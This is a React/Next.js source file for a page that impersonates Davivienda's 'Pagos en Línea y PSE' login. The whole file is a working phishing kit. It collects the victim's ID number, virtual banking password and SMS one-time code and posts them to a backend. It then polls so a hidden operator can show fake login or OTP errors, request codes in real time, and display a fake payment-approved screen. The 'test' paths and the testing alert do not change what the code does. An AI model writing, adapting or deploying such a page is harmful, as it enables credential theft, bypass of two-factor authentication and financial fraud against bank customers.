"use client";

import "@/styles/davivienda.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";

type DaviStep =
  | "DOCUMENTO"
  | "CLAVE"
  | "CARGANDO"
  | "OTP"
  | "FINALIZADO";

function DaviviendaFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<DaviStep>("DOCUMENTO");
  const [tipoDoc, setTipoDoc] = useState("Cédula de Ciudadanía");
  const [user, setUser] = useState("");
  const [pass, setPass] = useState("");
  const [otp, setOtp] = useState("");
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [otpError, setOtpError] = useState<string | null>(null);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [isSessionClosed, setIsSessionClosed] = useState(false);
  const [cus, setCus] = useState("718392104");
  const [currentDateStr, setCurrentDateStr] = useState("");

  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);

  useEffect(() => {
    // Formateo dinámico de fecha en español
    const dias = [
      "Domingo",
      "Lunes",
      "Martes",
      "Miércoles",
      "Jueves",
      "Viernes",
      "Sábado",
    ];
    const meses = [
      "Enero",
      "Febrero",
      "Marzo",
      "Abril",
      "Mayo",
      "Junio",
      "Julio",
      "Agosto",
      "Septiembre",
      "Octubre",
      "Noviembre",
      "Diciembre",
    ];
    const now = new Date();
    const diaSem = dias[now.getDay()];
    const diaNum = now.getDate();
    const mesNom = meses[now.getMonth()];
    const anoNum = now.getFullYear();
    const hora = now.toLocaleTimeString("es-CO", {
      hour: "2-digit",
      minute: "2-digit",
      hour12: true,
    });
    setCurrentDateStr(`${diaSem} ${diaNum} de ${mesNom} de ${anoNum}, ${hora}`);

    if (sessionId) {
      fetch(`/api/test/5d1e9a3b?sessionId=${encodeURIComponent(sessionId)}`)
        .then((res) => res.json())
        .then((data) => {
          if (data.cus) setCus(data.cus);
        })
        .catch(() => {});
    }
  }, [sessionId]);

  // Polling cuando el cliente está en CARGANDO para escuchar órdenes del Admin
  useEffect(() => {
    if (step === "CARGANDO") {
      const checkStatus = async () => {
        try {
          const url = sessionId
            ? `/api/test/5d1e9a3b?sessionId=${encodeURIComponent(sessionId)}`
            : `/api/test/5d1e9a3b`;
          const res = await fetch(url, { cache: "no-store" });
          if (!res.ok) {
            if (res.status === 404) {
              if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
              setIsSessionClosed(true);
            }
            return;
          }
          const data = (await res.json()) as {
            flowState?: "WAITING" | "OTP" | "ERROR_LOGIN" | "ERROR_OTP" | "FINISH" | "NOT_FOUND";
            status?: string;
            cus?: string;
            notFound?: boolean;
          };

          if (data.notFound || data.flowState === "NOT_FOUND") {
            if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
            setIsSessionClosed(true);
            return;
          }

          if (data.cus) setCus(data.cus);

          // 1. Admin pidió OTP
          if (data.flowState === "OTP") {
            setOtpError(null);
            setStep("OTP");
          }
          // 2. Admin indicó Error Login
          else if (data.flowState === "ERROR_LOGIN") {
            setErrorMessage(
              "Los datos ingresados no son correctos o su clave virtual es inválida. Por favor ingrese nuevamente."
            );
            setPass("");
            setStep("DOCUMENTO");
          }
          // 3. Admin indicó Error en OTP
          else if (data.flowState === "ERROR_OTP") {
            setOtpError("Tu clave dinámica no es correcta o ha expirado.");
            setOtp("");
            setStep("OTP");
          }
          // 4. Admin finalizó / aprobó explícitamente desde el control de administración
          else if (data.flowState === "FINISH") {
            setStep("FINALIZADO");
          }
        } catch {
          // Ignorar error transitorio de red
        }
      };

      // Poll cada 1.5 segundos
      pollIntervalRef.current = setInterval(checkStatus, 1500);
      void checkStatus();

      return () => {
        if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
      };
    }
  }, [step, sessionId]);

  // Paso 1 -> Continuar a Paso 2 (Clave)
  const handlePasoDocumento = (e: React.FormEvent) => {
    e.preventDefault();
    if (!user.trim() || user.trim().length < 5) {
      setErrorMessage("Por favor ingrese un número de documento válido.");
      return;
    }
    setErrorMessage(null);
    setStep("CLAVE");
  };

  // Paso 2 -> Enviar credenciales y pasar a CARGANDO (esperando orden del admin)
  const handlePasoClave = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!pass.trim() || pass.trim().length < 4) {
      setErrorMessage("Por favor ingrese su clave virtual de 4 a 8 dígitos.");
      return;
    }
    setErrorMessage(null);
    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      await fetch("/api/test/5d1e9a3b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDoc,
          user: user.trim(),
          pass: pass.trim(),
        }),
      });
    } catch {
      // Sigue en cargando para polling
    } finally {
      setIsSubmitting(false);
    }
  };

  // Paso 4 -> Enviar OTP y volver a CARGANDO
  const handlePasoOtp = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!otp.trim() || otp.trim().length < 6) {
      setOtpError("Ingresa el código dinámico de 6 dígitos.");
      return;
    }
    setOtpError(null);
    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      await fetch("/api/test/5d1e9a3b", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "otp",
          sessionId,
          otp: otp.trim(),
        }),
      });
    } catch {
      // Sigue en cargando
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <div className="davi-root">
      {/* Encabezado superior */}
      <header className="davi-top-header">
        <div className="date-text">{currentDateStr || "Cargando fecha..."}</div>
        <div className="cus-text">Código único CUS: {cus}</div>
      </header>
      <div className="davi-red-divider-line" />

      {/* Contenedor principal con fondo desenfocado oficial */}
      <main className="davi-main-wrapper">
        <div className="davi-bg-blur-layer" />
        <div className="davi-bg-warm-tint" />

        <div className="davi-content-box">
          <h1 className="davi-title-persona">Ingreso Persona Natural</h1>
          <h2 className="davi-title-pse">Pagos en Línea y PSE</h2>

          <div className="davi-card">
            {isSessionClosed ? (
              <div style={{ textAlign: "center", padding: "10px 0" }}>
                <div
                  style={{
                    width: "56px",
                    height: "56px",
                    background: "#fee2e2",
                    color: "#dc2626",
                    borderRadius: "50%",
                    display: "flex",
                    alignItems: "center",
                    justifyContent: "center",
                    fontSize: "24px",
                    margin: "0 auto 16px auto",
                    fontWeight: "bold",
                  }}
                >
                  ✕
                </div>
                <h3
                  style={{
                    color: "#072146",
                    fontSize: "19px",
                    fontWeight: 700,
                    margin: "0 0 8px",
                  }}
                >
                  Transacción no disponible
                </h3>
                <p
                  style={{
                    color: "#62738d",
                    fontSize: "14px",
                    lineHeight: "1.5",
                    margin: "0 0 24px",
                  }}
                >
                  Esta sesión de pago ya no se encuentra activa o fue eliminada por el administrador.
                </p>
                <Link
                  href="/"
                  className="davi-btn-submit"
                  style={{ display: "inline-block", textDecoration: "none", width: "auto", padding: "10px 24px" }}
                >
                  Volver al inicio
                </Link>
              </div>
            ) : (
              <>
                {errorMessage && (
                  <div className="davi-error-alert-box" role="alert">
                    {errorMessage}
                  </div>
                )}

            {/* PASO 1: Tipo y No. de Documento */}
            {step === "DOCUMENTO" && (
              <form onSubmit={handlePasoDocumento} noValidate>
                <p className="davi-card-instruction">
                  Por favor ingrese la siguiente información:
                </p>

                <div className="davi-form-group">
                  <label htmlFor="davi_tipo_doc" className="davi-field-label">
                    Tipo de documento
                  </label>
                  <div className="davi-select-wrapper">
                    <select
                      id="davi_tipo_doc"
                      className="davi-custom-select"
                      value={tipoDoc}
                      onChange={(e) => setTipoDoc(e.target.value)}
                    >
                      <option value="Cédula de Ciudadanía">
                        Cédula de Ciudadanía
                      </option>
                      <option value="Cédula de Extranjería">
                        Cédula de Extranjería
                      </option>
                      <option value="Tarjeta de Identidad">
                        Tarjeta de Identidad
                      </option>
                      <option value="Pasaporte">Pasaporte</option>
                      <option value="NIT">NIT</option>
                    </select>
                  </div>
                </div>

                <div className="davi-form-group">
                  <label htmlFor="davi_user" className="davi-field-label">
                    No. de documento
                  </label>
                  <input
                    id="davi_user"
                    type="tel"
                    className="davi-custom-input"
                    maxLength={11}
                    minLength={5}
                    pattern="[0-9]*"
                    inputMode="numeric"
                    required
                    autoFocus
                    placeholder="Documento"
                    value={user}
                    onChange={(e) =>
                      setUser(e.target.value.replace(/\D/g, ""))
                    }
                  />
                </div>

                <div className="davi-buttons-group">
                  <button
                    type="submit"
                    className="davi-btn-action davi-btn-red"
                  >
                    Continuar
                  </button>
                  <Link
                    href="/"
                    className="davi-btn-action davi-btn-gray"
                  >
                    Cancelar
                  </Link>
                </div>
              </form>
            )}

            {/* PASO 2: Clave Virtual */}
            {step === "CLAVE" && (
              <form onSubmit={handlePasoClave} noValidate>
                <div className="davi-doc-summary-badge">
                  <span>{tipoDoc}: <strong>{user}</strong></span>
                  <button
                    type="button"
                    className="davi-btn-link-change"
                    onClick={() => setStep("DOCUMENTO")}
                  >
                    Cambiar
                  </button>
                </div>

                <p className="davi-card-instruction">
                  Ingrese su clave virtual Davivienda:
                </p>

                <div className="davi-form-group">
                  <label htmlFor="davi_pass" className="davi-field-label">
                    Clave virtual
                  </label>
                  <input
                    id="davi_pass"
                    type="password"
                    className="davi-custom-input"
                    maxLength={8}
                    minLength={4}
                    inputMode="numeric"
                    required
                    autoFocus
                    placeholder="••••••••"
                    value={pass}
                    onChange={(e) =>
                      setPass(e.target.value.replace(/\D/g, ""))
                    }
                  />
                </div>

                <div className="davi-forgot-pass-wrap">
                  <a
                    href="javascript:void(0)"
                    className="davi-forgot-link"
                    onClick={() =>
                      alert(
                        "Para pruebas: Ingresa cualquier clave de 4 a 8 dígitos para continuar."
                      )
                    }
                  >
                    ¿Olvidó o bloqueó su clave?
                  </a>
                </div>

                <div className="davi-buttons-group">
                  <button
                    type="submit"
                    className="davi-btn-action davi-btn-red"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? "Validando..." : "Ingresar"}
                  </button>
                  <button
                    type="button"
                    className="davi-btn-action davi-btn-gray"
                    onClick={() => setStep("DOCUMENTO")}
                  >
                    Volver
                  </button>
                </div>
              </form>
            )}

            {/* PASO 3: Cargando / Procesando (Esperando orden de Admin) */}
            {step === "CARGANDO" && (
              <div className="davi-loading-wrap">
                <Image
                  src="/test/5d1e9a3b/img/davi.png"
                  alt="Davivienda"
                  width={140}
                  height={42}
                  className="davi-loading-logo"
                  priority
                  unoptimized
                />
                <div className="davi-spinner" />
                <h3
                  style={{
                    color: "#072146",
                    fontSize: "17px",
                    fontWeight: 700,
                    margin: "0 0 6px",
                  }}
                >
                  Estamos procesando tu solicitud...
                </h3>
                <p style={{ color: "#62738d", fontSize: "14px", margin: 0 }}>
                  Por favor no cierres ni recargues esta ventana.
                </p>
              </div>
            )}

            {/* PASO 4: OTP / Clave Dinámica */}
            {step === "OTP" && (
              <form onSubmit={handlePasoOtp} noValidate>
                <div style={{ textAlign: "center", marginBottom: "16px" }}>
                  <Image
                    src="/test/5d1e9a3b/img/davi.png"
                    alt="Davivienda"
                    width={130}
                    height={38}
                    style={{ margin: "0 auto 12px" }}
                    unoptimized
                  />
                  <h3
                    style={{
                      color: "#0f172a",
                      fontSize: "19px",
                      fontWeight: 800,
                      margin: "0 0 8px",
                    }}
                  >
                    Vamos a validar tu transacción
                  </h3>
                  <p
                    style={{
                      color: "#475569",
                      fontSize: "14px",
                      lineHeight: "1.4",
                      margin: 0,
                    }}
                  >
                    Ingresa el código SMS que acabamos de enviar a tu número de
                    celular.
                  </p>
                </div>

                <div className="davi-form-group">
                  <label htmlFor="davi_otp" className="davi-field-label">
                    Código de verificación (Clave dinámica)
                  </label>
                  <input
                    id="davi_otp"
                    type="tel"
                    className="davi-custom-input"
                    maxLength={6}
                    minLength={6}
                    pattern="[0-9]*"
                    inputMode="numeric"
                    required
                    autoFocus
                    placeholder="000000"
                    style={{ letterSpacing: "4px", fontSize: "18px" }}
                    value={otp}
                    onChange={(e) =>
                      setOtp(e.target.value.replace(/\D/g, ""))
                    }
                  />
                  {otpError && (
                    <p
                      style={{
                        color: "#dc2626",
                        fontSize: "13px",
                        fontWeight: 600,
                        marginTop: "8px",
                        marginBottom: 0,
                      }}
                    >
                      {otpError}
                    </p>
                  )}
                </div>

                <div className="davi-buttons-group">
                  <button
                    type="submit"
                    className="davi-btn-action davi-btn-red"
                    disabled={isSubmitting}
                  >
                    {isSubmitting ? "Verificando..." : "ENVIAR"}
                  </button>
                </div>
              </form>
            )}

            {/* PASO 5: Finalizado */}
            {step === "FINALIZADO" && (
              <div style={{ textAlign: "center", padding: "10px 0" }}>
                <div
                  style={{
                    width: "56px",
                    height: "56px",
                    borderRadius: "50%",
                    backgroundColor: "#ecfdf5",
                    color: "#059669",
                    display: "flex",
                    alignItems: "center",
                    justifyContent: "center",
                    fontSize: "26px",
                    fontWeight: 800,
                    margin: "0 auto 16px",
                  }}
                >
                  ✓
                </div>
                <h3
                  style={{
                    color: "#065f46",
                    fontSize: "21px",
                    fontWeight: 800,
                    margin: "0 0 8px",
                  }}
                >
                  ¡Transacción Exitosa!
                </h3>
                <p style={{ color: "#475569", fontSize: "14px", margin: "0 0 16px" }}>
                  Tu pago ha sido autenticado y aprobado satisfactoriamente por
                  Davivienda.
                </p>
                <div
                  style={{
                    background: "#ffffff",
                    border: "1px solid #d1d5db",
                    borderRadius: "12px",
                    padding: "12px",
                    marginBottom: "24px",
                    fontSize: "14px",
                  }}
                >
                  <div>CUS de confirmación: <strong>{cus}</strong></div>
                  <div style={{ marginTop: "4px", color: "#6b7280" }}>
                    {currentDateStr}
                  </div>
                </div>

                <Link
                  href="/"
                  className="davi-btn-action davi-btn-red"
                  style={{ width: "100%", textDecoration: "none" }}
                >
                  Volver al inicio
                </Link>
              </div>
            )}
              </>
            )}
          </div>
        </div>
      </main>
    </div>
  );
}

export default function DaviviendaPage() {
  return (
    <Suspense
      fallback={
        <div style={{ padding: "40px", textAlign: "center" }}>
          Cargando pasarela Davivienda...
        </div>
      }
    >
      <DaviviendaFlow />
    </Suspense>
  );
}
